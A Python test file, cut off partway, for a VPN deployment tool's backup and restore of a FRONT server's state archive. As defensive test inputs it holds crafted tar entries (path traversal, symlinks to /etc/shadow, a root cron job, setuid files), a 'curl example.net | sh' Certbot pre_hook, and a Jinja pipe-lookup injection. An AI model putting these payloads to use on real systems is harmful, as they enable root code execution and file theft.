"""Копия состояния FRONT на ENTRY и восстановление FRONT на новом сервере.

До этого состояние FRONT (реестр VLESS-пользователей, ключи ссылок подписки,
правки списка «напрямую», резервные каскады, пара VLESS Encryption, сертификат)
жило только на самом сервере. Команда замены --replace-front сначала читает
реестр с прежнего FRONT, поэтому погибший сервер нельзя было заменить вовсе, а
--enable-front отвечала, что FRONT уже подключён.

Здесь проверяются: разбор и проверка архива состояния, его хранение на
контроллере, обновление копии, команда kalimera-deploy --resume --restore-front
(новый сервер на прежнем домене), возврат к обычному состоянию, когда CDN дошёл
до нового сервера, и задачи роли front настоящим Ansible: архив, снятый с одного
каталога, раскладывается в другой.
"""

from __future__ import annotations

import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import yaml

from test_standby_exit import InstallerCase, deploy, read_vault, write_vault

ROOT = Path(__file__).parents[1]
OLD = "192.0.2.30"
NEW = "203.0.113.70"
ORIGIN = "front.example.com"
CDN = "cdn.example.com"
USERS = {"schema": 1, "users": [
    {"name": "phone", "id": "11111111-1111-4111-8111-111111111111", "mode": "cdn"},
    {"name": "tablet", "id": "22222222-2222-4222-8222-222222222222", "mode": "cdn"},
]}
TOKENS = {"schema": 1, "tokens": {"phone": "A" * 43, "gone": "B" * 43}}
PAIR = {"decryption": "mlkem768x25519plus.random.600s." + "d" * 40,
        "encryption": "mlkem768x25519plus.random.0rtt." + "e" * 40}


def certificate(days: float, name: str = ORIGIN) -> tuple[str, str]:
    """Самоподписанный сертификат имени, который истекает через days суток, и его закрытый ключ."""
    import datetime

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, name)])
    now = datetime.datetime.now(datetime.timezone.utc)
    built = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(subject)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(days=30))
        .not_valid_after(now + datetime.timedelta(days=days))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(name)]), critical=False)
        .sign(key, hashes.SHA256())
    )
    private = key.private_bytes(
        serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()
    )
    return built.public_bytes(serialization.Encoding.PEM).decode("ascii"), private.decode("ascii")


VALID_CERTIFICATE = certificate(60)
ACCOUNT = "0123456789abcdef0123456789abcdef"
ACCOUNT_DIR = f"accounts/acme-v02.api.letsencrypt.org/directory/{ACCOUNT}"
# Файл продления в том виде, в каком его пишет Certbot при получении сертификата
# способом webroot (роль front, задача «Получение: TLS-сертификат origin-домена»).
RENEWAL = f"""# renew_before_expiry = 30 days
version = 2.9.0
archive_dir = /etc/letsencrypt/archive/{ORIGIN}
cert = /etc/letsencrypt/live/{ORIGIN}/cert.pem
privkey = /etc/letsencrypt/live/{ORIGIN}/privkey.pem
chain = /etc/letsencrypt/live/{ORIGIN}/chain.pem
fullchain = /etc/letsencrypt/live/{ORIGIN}/fullchain.pem

# Options used in the renewal process
[renewalparams]
account = {ACCOUNT}
authenticator = webroot
webroot_path = /var/www/html,
server = https://acme-v02.api.letsencrypt.org/directory
key_type = ecdsa
[[webroot_map]]
{ORIGIN} = /var/www/html
"""
# Что остаётся от каталога после сборки заново: только это и ничего больше.
REBUILT = sorted(
    ["accounts", "accounts/acme-v02.api.letsencrypt.org", "accounts/acme-v02.api.letsencrypt.org/directory",
     ACCOUNT_DIR, f"{ACCOUNT_DIR}/meta.json", f"{ACCOUNT_DIR}/private_key.json", f"{ACCOUNT_DIR}/regr.json",
     "archive", f"archive/{ORIGIN}", "live", f"live/{ORIGIN}", "renewal", f"renewal/{ORIGIN}.conf"]
    + [f"archive/{ORIGIN}/{kind}1.pem" for kind in ("cert", "chain", "fullchain", "privkey")]
    + [f"live/{ORIGIN}/{kind}.pem" for kind in ("cert", "chain", "fullchain", "privkey")]
)


def letsencrypt_tree(
    material: tuple[str, str] = VALID_CERTIFICATE, renewal: str = RENEWAL
) -> dict[str, str | tuple[str]]:
    """Каталог Let's Encrypt настоящего сервера: путь -> содержимое файла либо (цель ссылки,)."""
    cert, key = material
    tree: dict[str, str | tuple[str]] = {
        f"{ACCOUNT_DIR}/meta.json": json.dumps({"creation_host": "front", "register_to_eff": None}),
        f"{ACCOUNT_DIR}/private_key.json": json.dumps({"kty": "EC", "crv": "P-256", "d": "x"}),
        f"{ACCOUNT_DIR}/regr.json": json.dumps({"body": {}, "uri": "https://acme-v02.api.letsencrypt.org/acme/acct/1"}),
        f"archive/{ORIGIN}/cert1.pem": cert,
        f"archive/{ORIGIN}/chain1.pem": cert,
        f"archive/{ORIGIN}/fullchain1.pem": cert + cert,
        f"archive/{ORIGIN}/privkey1.pem": key,
        f"renewal/{ORIGIN}.conf": renewal,
        # То, что на настоящем сервере есть, но на новый сервер не переносится.
        "live/README": "This directory contains your keys and certificates.\n",
        "renewal-hooks/deploy/90-kalimerawg-front": "#!/bin/sh\nsystemctl reload nginx\n",
    }
    for kind in ("cert", "chain", "fullchain", "privkey"):
        tree[f"live/{ORIGIN}/{kind}.pem"] = (f"../../archive/{ORIGIN}/{kind}1.pem",)
    return tree


def letsencrypt_archive(
    extra: list[tuple[str, str, str]] | None = None,
    material: tuple[str, str] = VALID_CERTIFICATE,
    renewal: str = RENEWAL,
    without: tuple[str, ...] = (),
) -> bytes:
    """Каталог Let's Encrypt, как его собирает tar на сервере; extra - что подложил бы чужой."""
    stream = io.BytesIO()
    with tarfile.open(fileobj=stream, mode="w") as bundle:
        def folder(name: str) -> None:
            item = tarfile.TarInfo(name)
            item.type = tarfile.DIRTYPE
            item.mode = 0o700
            bundle.addfile(item)

        def regular(name: str, text: str, mode: int = 0o600) -> None:
            data = text.encode()
            item = tarfile.TarInfo(name)
            item.size = len(data)
            item.mode = mode
            item.uid = item.gid = 1000
            bundle.addfile(item, io.BytesIO(data))

        def link(name: str, target: str) -> None:
            item = tarfile.TarInfo(name)
            item.type = tarfile.SYMTYPE
            item.linkname = target
            bundle.addfile(item)

        folder(".")
        made: set[str] = set()
        for path, content in letsencrypt_tree(material, renewal).items():
            if path in without:
                continue
            parts = path.split("/")
            for depth in range(1, len(parts)):
                parent = "/".join(parts[:depth])
                if parent not in made:
                    made.add(parent)
                    folder(f"./{parent}")
            if isinstance(content, tuple):
                link(f"./{path}", content[0])
            else:
                regular(f"./{path}", content)
        for kind, name, value in extra or []:
            if kind == "file":
                regular(name, value)
            elif kind == "link":
                link(name, value)
            elif kind == "dir":
                folder(name)
            elif kind == "suid":
                regular(name, value, 0o4755)
            else:
                item = tarfile.TarInfo(name)
                item.type = tarfile.FIFOTYPE
                bundle.addfile(item)
    return stream.getvalue()


def state_archive(
    files: dict[str, object] | None = None,
    pair: dict[str, str] | None = PAIR,
    letsencrypt: bytes | None = b"",
    extra: dict[str, bytes] | None = None,
) -> bytes:
    """Архив состояния FRONT в том виде, в каком его собирает роль (tasks/read-state.yml)."""
    documents: dict[str, object] = {"users.json": USERS, "subscriptions.json": TOKENS,
                                    "direct.json": {"schema": 1, "devices": {}}}
    documents.update(files or {})
    members: dict[str, bytes] = {}
    for name, document in documents.items():
        if document is not None:
            members[f"./state/{name}"] = document if isinstance(document, bytes) else json.dumps(document).encode()
    for key, value in (pair or {}).items():
        members[f"./pair/{key}"] = (value + "\n").encode()
    if letsencrypt is not None:
        members["./letsencrypt.tar"] = letsencrypt or letsencrypt_archive()
    members.update(extra or {})
    stream = io.BytesIO()
    with tarfile.open(fileobj=stream, mode="w:gz") as bundle:
        for name in (".", "./state", "./pair"):
            item = tarfile.TarInfo(name)
            item.type = tarfile.DIRTYPE
            bundle.addfile(item)
        for name, data in members.items():
            item = tarfile.TarInfo(name)
            item.size = len(data)
            bundle.addfile(item, io.BytesIO(data))
    return stream.getvalue()


def parsed(archive: bytes | None = None, **keywords: object) -> object:
    return deploy.parse_front_state(state_archive(**keywords) if archive is None else archive, ORIGIN)


def members_of(letsencrypt: bytes) -> dict[str, tarfile.TarInfo]:
    with tarfile.open(fileobj=io.BytesIO(letsencrypt), mode="r:") as bundle:
        return {member.name: member for member in bundle}


class ArchiveTests(unittest.TestCase):
    """Архив пришёл с сервера и попадёт на новый сервер: берётся только ожидаемое."""

    def refused(self, archive: bytes) -> str:
        with self.assertRaises(ValueError) as stopped:
            deploy.parse_front_state(archive, ORIGIN)
        return str(stopped.exception)

    def test_good_archive_is_read_and_counted(self) -> None:
        state = parsed()
        self.assertEqual((state.users, state.links), (2, 1), "ссылка удалённого пользователя не считается")
        self.assertEqual(state.pair, PAIR)
        self.assertIsNotNone(state.letsencrypt)
        self.assertEqual(state.certificate_note, "")
        self.assertEqual(sorted(state.files), ["direct.json", "subscriptions.json", "users.json"])
        # Реестр собран заново из проверенных полей; остальное - как на сервере.
        self.assertEqual(json.loads(state.files["users.json"]), USERS)
        self.assertEqual(json.loads(state.files["subscriptions.json"]), TOKENS)
        # Отпечаток зависит от содержимого, а не от времени сборки архива.
        self.assertEqual(state.digest, parsed().digest)
        changed = dict(TOKENS, tokens={"phone": "C" * 43})
        self.assertNotEqual(state.digest, parsed(files={"subscriptions.json": changed}).digest)

    def test_server_without_a_certificate_or_a_pair_is_still_copied(self) -> None:
        state = parsed(pair=None, letsencrypt=None)
        self.assertIsNone(state.pair)
        self.assertIsNone(state.letsencrypt)
        self.assertEqual(state.certificate_note, "")

    def test_unexpected_or_broken_content_is_refused(self) -> None:
        self.assertIn("нет реестра", self.refused(state_archive({"users.json": None})))
        self.assertIn("неожиданный файл", self.refused(state_archive(extra={"./state/authorized_keys": b"x"})))
        self.assertIn("неожиданный файл", self.refused(state_archive(extra={"./../etc/cron.d/x": b"x"})))
        self.assertIn("не разбирается", self.refused(state_archive({"direct.json": b"{"})))
        self.assertIn("не является словарём", self.refused(state_archive({"direct.json": b"[]"})))
        self.assertIn("пара VLESS Encryption", self.refused(state_archive(pair={"decryption": PAIR["decryption"]})))
        self.assertIn("пара VLESS Encryption",
                      self.refused(state_archive(pair=dict(PAIR, encryption="{{ lookup('pipe', 'id') }}"))))
        self.assertIn("не читается", self.refused(b"not an archive"))
        bad_users = {"schema": 1, "users": [{"name": "phone", "id": "not-a-uuid", "mode": "cdn"}]}
        self.assertIn("некорректный UUID", self.refused(state_archive({"users.json": bad_users})))
        with mock.patch.object(deploy, "FRONT_STATE_MAX_BYTES", 16):
            self.assertIn("больше допустимого", self.refused(state_archive()))
        with mock.patch.object(deploy, "FRONT_STATE_MAX_MEMBERS", 5):
            self.assertIn("объектов больше допустимого", self.refused(state_archive()))

    def test_content_made_to_break_the_installer_is_only_refused(self) -> None:
        # Раньше такой реестр останавливал установщик с TypeError: вместе с ним не
        # создавалась и копия состояния контроллера.
        for users in ({"users": 5}, {"schema": 1, "users": [5]}, {"schema": 1, "users": {"a": 1}}):
            with self.subTest(users=users):
                self.assertIn("реестр", self.refused(state_archive({"users.json": users})).lower())
        deep = b"[" * 200000 + b"]" * 200000
        self.assertIn("не разбирается", self.refused(state_archive({"direct.json": deep})))

    def test_certificate_directory_is_built_anew_from_checked_parts(self) -> None:
        state = parsed()
        members = members_of(state.letsencrypt)
        # Файл README и команды renewal-hooks настоящего сервера в новый архив не идут.
        self.assertEqual(sorted(members), REBUILT)
        for name, member in members.items():
            with self.subTest(name=name):
                self.assertEqual((member.uid, member.gid, member.uname), (0, 0, "root"))
                self.assertFalse(member.mode & ~0o777 and not member.issym())
        self.assertEqual(members[f"archive/{ORIGIN}/privkey1.pem"].mode, 0o600)
        self.assertEqual(members[f"{ACCOUNT_DIR}/private_key.json"].mode, 0o400)
        self.assertEqual(members[f"live/{ORIGIN}/fullchain.pem"].linkname, f"../../archive/{ORIGIN}/fullchain1.pem")
        with tarfile.open(fileobj=io.BytesIO(state.letsencrypt), mode="r:") as bundle:
            renewal = bundle.extractfile(f"renewal/{ORIGIN}.conf").read().decode()
            chain = bundle.extractfile(f"archive/{ORIGIN}/fullchain1.pem").read().decode()
            key = bundle.extractfile(f"archive/{ORIGIN}/privkey1.pem").read().decode()
        # Настройки продления - только известные строки, без комментариев.
        self.assertEqual(renewal, "\n".join(
            line for line in RENEWAL.splitlines() if line and not line.startswith("#")) + "\n")
        self.assertEqual((chain, key), (VALID_CERTIFICATE[0] * 2, VALID_CERTIFICATE[1]))
        # Тот же каталог даёт тот же архив: отпечаток копии не меняется без причины.
        self.assertEqual(state.letsencrypt, parsed().letsencrypt)

    def test_nothing_a_stranger_planted_reaches_the_new_server(self) -> None:
        # Сам архив с сервера на новый сервер не идёт, поэтому всё, чего установщик
        # не ждёт, просто не попадает в собранный заново каталог: чужие команды
        # Certbot, ссылки наружу и через другую ссылку, особые файлы, права setuid.
        for extra in (
            [("file", "../outside", "x"), ("file", "/etc/cron.d/x", "x")],
            [("link", "./live/evil", "/etc/shadow"), ("link", "./live/evil2", "../../etc/shadow")],
            [("dir", "./deep", ""), ("link", "./deep/s", ".."), ("link", "./l2", "deep/s/../../etc/cron.d"),
             ("file", "./l2/job", "* * * * * root id\n")],
            [("fifo", "./pipe", ""), ("suid", "./renewal/tool", "x")],
            [("file", "./renewal-hooks/pre/own", "#!/bin/sh\nid\n"), ("file", "./cli.ini", "pre-hook = id\n")],
            [("file", "./renewal/other.example.com.conf", "pre_hook = id\n"),
             ("file", "./archive/other.example.com/privkey1.pem", "x")],
            [("file", f"./{ACCOUNT_DIR}/extra.json", "{}"), ("file", f"./archive/{ORIGIN}/privkey1.pem.sh", "x")],
        ):
            with self.subTest(extra=extra):
                state = parsed(letsencrypt=letsencrypt_archive(extra))
                self.assertEqual(sorted(members_of(state.letsencrypt)), REBUILT)

    def test_certificate_that_cannot_be_trusted_is_left_behind_with_a_reason(self) -> None:
        # Копия при этом принимается: пользователи и ссылки переносятся, а новый
        # сервер получает новый сертификат, как при первой установке.
        other = certificate(60)
        for keywords, reason in (
            # Certbot выполняет команды из файла продления от root.
            ({"renewal": RENEWAL + "pre_hook = curl example.net | sh\n"}, "которой установщик не ждёт (pre_hook)"),
            ({"renewal": RENEWAL.replace("authenticator = webroot", "authenticator = manual")},
             "которой установщик не ждёт (authenticator)"),
            ({"renewal": RENEWAL.replace(f"archive/{ORIGIN}", "archive/../../root")}, "которой установщик не ждёт"),
            ({"renewal": RENEWAL.replace("acme-v02.api.letsencrypt.org", "acme.example.net")},
             "которой установщик не ждёт (server)"),
            ({"renewal": "version = 2.9.0\n"}, "настройки продления неполны"),
            ({"without": (f"renewal/{ORIGIN}.conf",)}, "нет настроек продления"),
            ({"without": (f"{ACCOUNT_DIR}/regr.json",)}, "нет учётной записи Let's Encrypt"),
            ({"without": (f"archive/{ORIGIN}/chain1.pem",)}, "нет файла действующего выпуска"),
            ({"without": (f"live/{ORIGIN}/privkey.pem",)}, f"нет ссылки live/{ORIGIN}/privkey.pem"),
            ({"material": (VALID_CERTIFICATE[0], other[1])}, "закрытый ключ не подходит к сертификату"),
            ({"material": ("CERTIFICATE\n", VALID_CERTIFICATE[1])}, "не разбирается"),
            ({"material": certificate(60, "other.example.com")}, "выпущен не на origin-домен"),
            ({"extra": [("link", f"./live/{ORIGIN}/cert.pem", "../../../etc/ssl/certs/ca.pem")]},
             f"нет ссылки live/{ORIGIN}/cert.pem"),
        ):
            with self.subTest(reason=reason):
                state = parsed(letsencrypt=letsencrypt_archive(**keywords))
                self.assertIsNone(state.letsencrypt)
                self.assertIn(reason, state.certificate_note)
                self.assertEqual(state.users, 2)
                usable, text = deploy.front_certificate_note(state, ORIGIN)
                self.assertFalse(usable)
                self.assertIn("сертификат не переносится (", text)
                self.assertIn("новый сервер получит новый", text)
        state = parsed(letsencrypt=b"garbage")
        self.assertIn("архив не читается", state.certificate_note)
        # Имя строки с управляющими знаками печатается без них.
        state = parsed(letsencrypt=letsencrypt_archive(renewal=RENEWAL + "pre\x1b[31m_hook = id\n"))
        self.assertNotIn("\x1b", state.certificate_note)

    def test_certificate_that_expired_is_not_carried_to_the_new_server(self) -> None:
        # Иначе новый сервер начал бы работу с сертификатом, которому CDN не поверит.
        import time

        def note(**keywords: object) -> tuple[bool, str]:
            return deploy.front_certificate_note(parsed(**keywords), ORIGIN)

        usable, text = note()
        self.assertTrue(usable)
        day = time.strftime("%Y-%m-%d", time.gmtime(time.time() + 60 * 86400))
        self.assertEqual(text, f"сертификат действует до {day}")
        for days in (-3, 0.5):
            usable, text = note(letsencrypt=letsencrypt_archive(material=certificate(days)))
            self.assertFalse(usable)
            self.assertIn("сертификат истёк или истекает", text)
            self.assertIn("новый сервер получит новый", text)
        self.assertEqual(note(letsencrypt=None), (False, "сертификата нет, новый сервер получит новый"))
        # Сертификат другого имени к origin-домену не относится.
        self.assertIsNone(deploy.front_certificate_expiry(parsed().letsencrypt, "other.example.com"))


class FrontCase(InstallerCase):
    """Каскад с FRONT за CDN и каталог состояния контроллера."""

    def setUp(self) -> None:
        super().setUp()
        deploy.yaml_write(self.front_path, {
            "awg_node_role": "front", "front_enabled": True, "front_relay_enabled": True,
            "front_active_id": "front-1", "front_replacement_state": "active",
            "front_access_modes": ["cdn"], "front_cdn_domain": CDN, "front_origin_domain": ORIGIN,
            "front_xhttp_path": "/Path123", "front_certbot_email": "owner@example.com",
        })
        hosts = deploy.load_yaml(self.hosts_path)
        hosts["all"]["children"]["front"]["hosts"]["front-managed"].update({
            "ansible_user": "kalimera", "ansible_become": True, "ansible_become_method": "sudo",
            "ansible_become_password": "{{ vault_front_kalimera_password }}",
            "ansible_ssh_private_key_file": str(self.home / ".ssh" / "awg-iac-production"),
            "security_allow_ssh_port_change": False, "security_previous_ssh_port": 22,
        })
        deploy.yaml_write(self.hosts_path, hosts)
        vault = read_vault(self.vault_path)
        vault.update({
            "vault_runtime_exchange_private_keys": {"entry-managed": "entry-x", "front-managed": "front-x"},
            "vault_runtime_exchange_public_keys": {"entry-managed": "entry-p", "front-managed": "front-p"},
            "vault_front_vless_users": {"schema": 1, "users": []},
        })
        write_vault(self.vault_path, vault)
        self.state_root = self.root / "state"
        self.state_root.mkdir()
        self.report_dir = self.root / "var" / "controller-backup"
        patcher = mock.patch.object(deploy, "CONTROLLER_BACKUP_DIR", self.report_dir)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.addCleanup(deploy.DEFERRED_HOSTS.clear)
        self.addCleanup(setattr, deploy, "FRONT_RESTORE_DIR", None)

    def copy(self, archive: bytes | None = None) -> tuple[object, str]:
        """Обновить копию: FRONT отдаёт archive (None - не ответил)."""
        output = io.StringIO()
        with mock.patch.object(deploy, "fetch_front_state", return_value=archive), mock.patch("sys.stdout", output):
            result = deploy.copy_front_state(ROOT, self.production, self.vault_password, self.state_root)
        return result, output.getvalue()

    def front(self) -> dict:
        return deploy.load_yaml(self.hosts_path)["all"]["children"]["front"]["hosts"]["front-managed"]


class CopyTests(FrontCase):
    def test_copy_is_kept_encrypted_and_reported_without_secrets(self) -> None:
        result, output = self.copy(state_archive())
        self.assertIs(result, True)
        self.assertIn("Копия состояния FRONT обновлена: пользователей 2, ссылок подписки 1, сертификат есть.", output)
        stored, status_path = deploy.front_state_location(self.state_root)
        text = stored.read_text(encoding="ascii")
        self.assertTrue(text.startswith("$ANSIBLE_VAULT;"))
        for secret in ("11111111-1111-4111-8111-111111111111", "A" * 43, "d" * 40):
            self.assertNotIn(secret, text)
            self.assertNotIn(secret, status_path.read_text(encoding="utf-8"))
        status = deploy.front_state_status(self.state_root)
        self.assertEqual((status["users"], status["links"], status["origin"], status["address"]),
                         (2, 1, ORIGIN, OLD))
        self.assertIs(status["certificate"], True)
        # Копия открывается паролем Vault и проходит ту же проверку, что архив с сервера.
        restored = deploy.load_front_state(self.state_root, self.vault_password)
        self.assertEqual(restored.digest, status["digest"])
        # Строка для cascade-check: время сверки, число пользователей и ссылок.
        fields = (self.report_dir / "front-state").read_text(encoding="utf-8").strip().split("\t")
        self.assertEqual(len(fields), 5)
        self.assertTrue(fields[0].isdigit())
        self.assertEqual(fields[2:], ["2", "1", status["digest"]])
        # Копия лежит в каталоге состояния контроллера и не входит в inventory.
        self.assertEqual(stored.parent.parent, self.state_root)
        self.assertNotIn(self.production, stored.parents)

    def test_unchanged_state_does_not_rewrite_the_copy(self) -> None:
        # Иначе копия состояния контроллера менялась бы каждый день без причины.
        self.copy(state_archive())
        stored, status_path = deploy.front_state_location(self.state_root)
        before = (stored.read_bytes(), status_path.read_bytes())
        (self.report_dir / "front-state").unlink()
        result, output = self.copy(state_archive())
        self.assertIs(result, True)
        self.assertIn("Копия состояния FRONT актуальна", output)
        self.assertEqual((stored.read_bytes(), status_path.read_bytes()), before)
        # Сверка всё равно отмечена: по ней cascade-check судит о свежести копии.
        self.assertTrue((self.report_dir / "front-state").is_file())

    def test_silent_or_broken_front_keeps_the_previous_copy(self) -> None:
        self.copy(state_archive())
        stored, _status = deploy.front_state_location(self.state_root)
        before = stored.read_bytes()
        result, output = self.copy(None)
        self.assertIs(result, False)
        self.assertIn("сервер не ответил или не отдал архив", output)
        result, output = self.copy(state_archive(extra={"./state/passwd": b"x"}))
        self.assertIs(result, False)
        self.assertIn("неожиданный файл", output)
        deploy.DEFERRED_HOSTS[:] = ["front-managed"]
        result, output = self.copy(state_archive({"subscriptions.json": {"schema": 1, "tokens": {}}}))
        self.assertIs(result, False)
        self.assertIn("сервер пропущен в этом запуске", output)
        self.assertEqual(stored.read_bytes(), before)

    def test_previous_copy_stays_next_to_the_new_one(self) -> None:
        self.copy(state_archive())
        stored, status_path = deploy.front_state_location(self.state_root)
        first = (stored.read_bytes(), status_path.read_bytes())
        one_user = {"schema": 1, "users": USERS["users"][:1]}
        _result, output = self.copy(state_archive({"users.json": one_user}))
        self.assertIn("Пользователей стало меньше: было 2", output)
        previous = (stored.with_name("state.previous.vault").read_bytes(),
                    status_path.with_name("status.previous.json").read_bytes())
        self.assertEqual(previous, first)
        self.assertEqual(deploy.front_state_status(self.state_root)["users"], 1)

    def test_server_that_lost_its_users_does_not_replace_the_copy(self) -> None:
        # Сервер без пользователей и без копии: копировать нечего, и это не неисправность.
        empty = {"schema": 1, "users": []}
        result, output = self.copy(state_archive({"users.json": empty}))
        self.assertIs(result, True)
        self.assertIn("На FRONT нет VLESS-пользователей: копия состояния не нужна", output)
        self.assertIsNone(deploy.front_state_status(self.state_root))
        self.assertEqual((self.report_dir / "front-state").read_text(encoding="utf-8").split("\t")[2:4], ["0", "0"])
        # В копии пользователи есть, а сервер вдруг пуст: копия остаётся.
        self.copy(state_archive())
        stored, _status = deploy.front_state_location(self.state_root)
        before = stored.read_bytes()
        result, output = self.copy(state_archive({"users.json": empty}))
        self.assertIs(result, False)
        self.assertIn("на сервере нет VLESS-пользователей, а в копии их 2", output)
        self.assertEqual(stored.read_bytes(), before)

    def test_content_made_to_break_the_installer_does_not_stop_it(self) -> None:
        self.copy(state_archive())
        stored, _status = deploy.front_state_location(self.state_root)
        before = stored.read_bytes()
        for files in ({"users.json": {"users": 5}}, {"direct.json": b"[" * 200000 + b"]" * 200000}):
            result, output = self.copy(state_archive(files))
            self.assertIs(result, False)
            self.assertIn("Прежняя копия сохранена", output)
        with mock.patch.object(deploy, "parse_front_state", side_effect=MemoryError()):
            result, output = self.copy(state_archive())
        self.assertIs(result, False)
        self.assertIn("архив не прошёл проверку (MemoryError)", output)
        self.assertEqual(stored.read_bytes(), before)

    def test_archive_is_measured_before_it_is_read(self) -> None:
        def run(argv: list[str], **_keywords: object) -> subprocess.CompletedProcess:
            directory = json.loads(argv[argv.index("-e") + 1])["front_state_output_dir"]
            (Path(directory) / "front-state.tgz").write_bytes(b"x" * 64)
            return subprocess.CompletedProcess(argv, 0, "", "")

        with mock.patch.object(deploy.SESSION, "run", side_effect=run) as started, \
                mock.patch.object(deploy.shutil, "which", return_value="/usr/bin/ansible-playbook"):
            self.assertEqual(deploy.fetch_front_state(ROOT, self.production, self.vault_password), b"x" * 64)
            with mock.patch.object(deploy, "FRONT_STATE_MAX_BYTES", 16):
                self.assertIsNone(deploy.fetch_front_state(ROOT, self.production, self.vault_password))
        # Долгая программа идёт под присмотром сеанса deploy; пароль Vault - файлом.
        argv = started.call_args.args[0]
        self.assertIn("--vault-password-file", argv)
        self.assertTrue(argv[argv.index("-i") + 1].endswith("hosts.yml"))

    def test_unencrypted_archive_never_touches_the_controller_disk(self) -> None:
        # Архив приходит с FRONT незашифрованным. На управляющем узле (root) он
        # лежит в /run - в памяти, а не в /tmp на диске.
        with mock.patch.object(deploy.os, "geteuid", return_value=0), \
                mock.patch.object(deploy.os.path, "isdir", side_effect=lambda path: path == "/run"):
            self.assertEqual(deploy.volatile_directory(), "/run")
        with mock.patch.object(deploy.os, "geteuid", return_value=1000):
            self.assertIsNone(deploy.volatile_directory())
        with mock.patch.object(deploy.os, "geteuid", return_value=0), \
                mock.patch.object(deploy.os.path, "isdir", return_value=False):
            self.assertIsNone(deploy.volatile_directory())
        memory = self.root / "run"
        memory.mkdir()
        seen: list = []

        def run(argv: list[str], **_keywords: object) -> subprocess.CompletedProcess:
            variables = json.loads(argv[argv.index("-e") + 1])
            directory = Path(next(iter(variables.values())))
            seen.append(directory)
            if "front_state_output_dir" in variables:
                (directory / "front-state.tgz").write_bytes(b"x" * 8)
            return subprocess.CompletedProcess(argv, 0, "", "")

        with mock.patch.object(deploy, "volatile_directory", return_value=str(memory)), \
                mock.patch.object(deploy.SESSION, "run", side_effect=run), \
                mock.patch.object(deploy.subprocess, "run", side_effect=run), \
                mock.patch.object(deploy.shutil, "which", return_value="/usr/bin/ansible-playbook"):
            self.assertEqual(deploy.fetch_front_state(ROOT, self.production, self.vault_password), b"x" * 8)
            deploy.read_front_vless_encryption_pair(self.production, self.vault_password)
        self.assertEqual(len(seen), 2)
        for directory in seen:
            self.assertEqual(directory.parent, memory)
        # Каталоги с архивом и парой удалены сразу после чтения.
        self.assertEqual(list(memory.iterdir()), [])

    def test_cascade_without_front_has_nothing_to_copy(self) -> None:
        deploy.yaml_write(self.front_path, {"awg_node_role": "front"})
        self.assertEqual(self.copy(state_archive()), (None, ""))
        self.assertIsNone(deploy.front_state_status(self.state_root))

    def test_copy_with_another_password_does_not_open(self) -> None:
        self.copy(state_archive())
        other = self.root / "other.pass"
        other.write_bytes(b"another-password\n")
        with self.assertRaises(ValueError) as stopped:
            deploy.load_front_state(self.state_root, other)
        self.assertIn("файл копии не открывается", str(stopped.exception))

    def test_copy_is_taken_before_the_controller_backup(self) -> None:
        source = (ROOT / "scripts" / "lib" / "interactive_deploy.py").read_text(encoding="utf-8")
        body = source[source.index("def run_controller_backup("):source.index("def show_controller_backup_key(")]
        self.assertLess(body.index("copy_front_state("), body.index("if not local_controller(hosts_document):"))
        self.assertLess(body.index("copy_front_state("), body.index("controller_backup.build_archive("))

    def test_copy_is_unpacked_for_the_role(self) -> None:
        state = parsed()
        target = self.root / "unpacked"
        target.mkdir()
        deploy.unpack_front_state(state, target)
        found = sorted(path.relative_to(target).as_posix() for path in target.rglob("*") if path.is_file())
        self.assertEqual(found, ["letsencrypt.tar", "pair/decryption", "pair/encryption", "state/direct.json",
                                 "state/subscriptions.json", "state/users.json"])
        self.assertEqual((target / "pair" / "encryption").read_text(encoding="utf-8"), PAIR["encryption"] + "\n")
        for path in target.rglob("*"):
            if path.is_file():
                self.assertEqual(path.stat().st_mode & 0o077, 0, path)


class RestoreCase(FrontCase):
    def restore(
        self,
        address: str = NEW,
        user: str = "root",
        confirmations: tuple[bool, ...] = (True,),
        silent: tuple[str, ...] = (OLD,),
        password: str = "initial-password",
        resolved: tuple[str, ...] = (NEW,),
        retry: tuple[str, ...] = (),
        skip_allowed: bool = False,
        inventory_at_start: str = "",
        key_file: str = "",
    ) -> bool:
        """silent - адреса, которые не отвечают по SSH; resolved - что отвечает DNS об origin-домене.

        key_file - ответ на вопрос о файле ключа владельца. Вопрос задаётся после
        пустого пароля; пустой ответ - на сервере уже стоит управляющий ключ.
        """
        answers = iter([address, user, *([key_file] if not password else []), *retry])
        ports = iter([22, 56777])
        decisions = iter(confirmations)
        records = iter(resolved)
        self.events: list[str] = []

        def resolve(value: str, _label: str) -> str:
            return next(records) if value == ORIGIN else value

        def refresh(*_arguments: object) -> bool:
            self.events.append("copy")
            return True

        with mock.patch.object(deploy, "prompt", side_effect=lambda *_a, **_k: next(answers)) as asked, \
                mock.patch.object(deploy, "prompt_port", side_effect=lambda *_a, **_k: next(ports)), \
                mock.patch.object(deploy, "prompt_bool", side_effect=lambda *_a, **_k: next(decisions)) as confirmed, \
                mock.patch.object(deploy.getpass, "getpass", return_value=password), \
                mock.patch.object(deploy, "ssh_connection_works",
                                  side_effect=lambda host, *_rest: host not in silent), \
                mock.patch.object(deploy, "passwordless_sudo_works", return_value=True), \
                mock.patch.object(deploy, "require_public_endpoint"), \
                mock.patch.object(deploy, "resolve_single_public_ipv4", side_effect=resolve), \
                mock.patch.object(deploy, "bootstrap_key",
                                  side_effect=lambda *_a, **_k: self.events.append("bootstrap") or "initial-password"), \
                mock.patch.object(deploy, "remote_observed_ssh_source_ipv4", return_value="192.0.2.10"), \
                mock.patch.object(deploy, "copy_front_state", side_effect=refresh), \
                mock.patch.object(deploy, "forget_ssh_host",
                                  side_effect=lambda host, _ports: self.events.append(f"forget {host}")), \
                mock.patch.object(deploy, "ui_panel") as panel, \
                mock.patch("builtins.print") as printed:
            self.asked = asked
            self.confirmed = confirmed
            self.panel = panel
            self.printed = printed
            return deploy.restore_front(
                self.production, self.vault_password, ROOT, self.state_root, inventory_at_start, skip_allowed
            )

    def snapshot(self) -> tuple:
        return (
